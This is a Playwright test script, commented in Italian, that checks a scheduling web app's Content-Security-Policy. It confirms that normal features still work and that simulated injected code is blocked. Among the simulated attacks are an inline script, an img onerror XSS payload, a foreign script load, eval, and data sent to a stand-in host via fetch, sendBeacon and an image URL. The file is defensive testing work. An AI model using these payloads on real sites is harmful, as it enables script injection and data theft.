// La riga Content-Security-Policy di index.html: la pagina carica solo file di questo sito e parla solo con il server
// dell'account. Qui si prova che l'app funziona senza infrangerla e che quello che proverebbe a fare del codice infilato
// da fuori (script scritti nella pagina, script di altri siti, eval, dati mandati altrove) viene fermato.
// Uso: node tests/security-policy.js   (serve il server su 8765)
const {chromium}=require('playwright');
const URL0='http://localhost:8765/index.html';
(async()=>{const b=await chromium.launch();let fail=0;const ok=(c,m)=>{console.log((c?'ok  ':'FAIL')+' '+m);if(!c)fail++;};
  const ctx=await b.newContext({viewport:{width:430,height:932},locale:'it-IT',timezoneId:'Europe/Rome',serviceWorkers:'block'});
  await ctx.route(/supabase\.co/,r=>r.fulfill({status:200,contentType:'application/json',body:'[]'}));
  await ctx.route(/altro-sito\.example/,r=>r.fulfill({status:200,contentType:'application/javascript',body:'window.__fuori=1'}));
  const p=await ctx.newPage();const errs=[];p.on('pageerror',e=>errs.push(String(e.message)));
  await p.addInitScript(()=>{window.__MYTURN_SUPA={url:'https://test.supabase.co',key:'anon',vapid:'x'};window.__csp=[];
    document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.effectiveDirective+' '+e.blockedURI));
    if(localStorage.getItem('__seed'))return;localStorage.setItem('__seed','1');localStorage.setItem('myturn-tour','1');localStorage.setItem('myturn-lang','de');
    const d={};for(let i=1;i<=28;i++)d['2026-12-'+String(i).padStart(2,'0')]=i%4?{k:'w',s:'06:00'}:{k:'r'};
    localStorage.setItem('myturn-v1',JSON.stringify({days:d,settings:{setup:1,country:'IT'},oc:{},j2:{},bp:{}}));});
  await p.goto(URL0);await p.waitForTimeout(900);
  const meta=await p.evaluate(()=>{const m=document.querySelector('meta[http-equiv="Content-Security-Policy"]');return m?m.content:'';});
  ok(/default-src 'self'/.test(meta)&&/script-src 'self' 'sha256-[A-Za-z0-9+\/=]+' 'wasm-unsafe-eval'/.test(meta)&&!/script-src[^;]*unsafe-inline/.test(meta)&&!/script-src[^;]*unsafe-eval'/.test(meta.replace(/wasm-unsafe-eval/g,'')),'la pagina dichiara cosa può caricare, senza eccezioni per gli script');

  // --- l'app, usata normalmente, non infrange niente
  ok(await p.evaluate(()=>!!window.myturnDebug&&document.getElementById('grid').children.length>20&&document.documentElement.lang==='de'),'l\'app parte (script della pagina, codice, paesi e lingua caricati)');
  await p.click('#toolsBtn');await p.waitForTimeout(300);await p.click('#helpBtn');await p.waitForTimeout(700);
  ok(await p.evaluate(()=>document.getElementById('hp').open&&document.getElementById('hp').innerText.length>300),'si apre la Guida (parte caricata quando serve)');
  await p.keyboard.press('Escape');await p.waitForTimeout(200);
  const lib=await p.evaluate(async()=>{try{const m=await import(new URL('vendor/pdfjs/pdf.min.mjs',location.href).href);return typeof m.getDocument==='function';}catch(e){return String(e);}});
  ok(lib===true,'si carica la libreria dei PDF ('+lib+')');
  const srv=await p.evaluate(async()=>{try{return (await fetch('https://test.supabase.co/rest/v1/prova')).ok;}catch(e){return false;}});
  ok(srv===true,'si parla con il server dell\'account');
  const img=await p.evaluate(()=>new Promise(res=>{const c=document.createElement('canvas');c.width=c.height=4;c.toBlob(bl=>{const i=new Image();i.onload=()=>res(true);i.onerror=()=>res(false);i.src=URL.createObjectURL(bl);});}));
  ok(img===true,'si vedono le immagini create dall\'app');
  const seen=await p.evaluate(()=>window.__csp.slice());
  ok(seen.length===0&&!errs.length,'fin qui nessuna regola infranta e nessun errore ('+seen.concat(errs).join(' | ')+')');

  // --- quello che farebbe del codice infilato da fuori
  const r=await p.evaluate(async()=>{const o={};
    const s=document.createElement('script');s.textContent='window.__dentro=1';document.body.appendChild(s);o.inline=!!window.__dentro;
    const d=document.createElement('div');d.innerHTML='<img src="x:" onerror="window.__attr=1">';document.body.appendChild(d);await new Promise(r=>setTimeout(r,300));o.attr=!!window.__attr;
    await new Promise(res=>{const e=document.createElement('script');e.src='https://altro-sito.example/x.js';e.onload=e.onerror=res;document.body.appendChild(e);});o.fuori=!!window.__fuori;
    try{o.eval=(0,eval)('1+1')===2;}catch(e){o.eval=false;}
    try{o.fn=new Function('return 2')()===2;}catch(e){o.fn=false;}
    try{await fetch('https://altro-sito.example/prendi?dati=1');o.invio=true;}catch(e){o.invio=false;}
    try{o.beacon=navigator.sendBeacon('https://altro-sito.example/prendi','dati');}catch(e){o.beacon=false;}
    const i=new Image();o.img=await new Promise(res=>{i.onload=()=>res(true);i.onerror=()=>res(false);i.src='https://altro-sito.example/pixel.png?dati=1';});
    return o;});
  ok(r.inline===false,'uno script scritto nella pagina da fuori non parte');
  ok(r.attr===false,'codice nascosto in un attributo (onerror=…) non parte');
  ok(r.fuori===false,'uno script preso da un altro sito non parte');
  ok(r.eval===false&&r.fn===false,'testo trasformato in codice (eval, new Function) non parte');
  ok(r.invio===false&&r.img===false,'i dati non possono essere mandati a un altro sito (né con una richiesta né con un\'immagine)');
  const after=await p.evaluate(()=>window.__csp.length);ok(after>=5,'ogni tentativo è stato fermato dal browser ('+after+' blocchi)');
  ok(await p.evaluate(()=>!!window.myturnDebug&&Object.keys(window.myturnDebug.S.days).length===28),'e l\'app è ancora lì con i suoi turni');

  await b.close();console.log(fail?'\n'+fail+' FALLITI':'\ntutto ok');process.exit(fail?1:0);
})().catch(e=>{console.error('ERRORE',e);process.exit(1);});
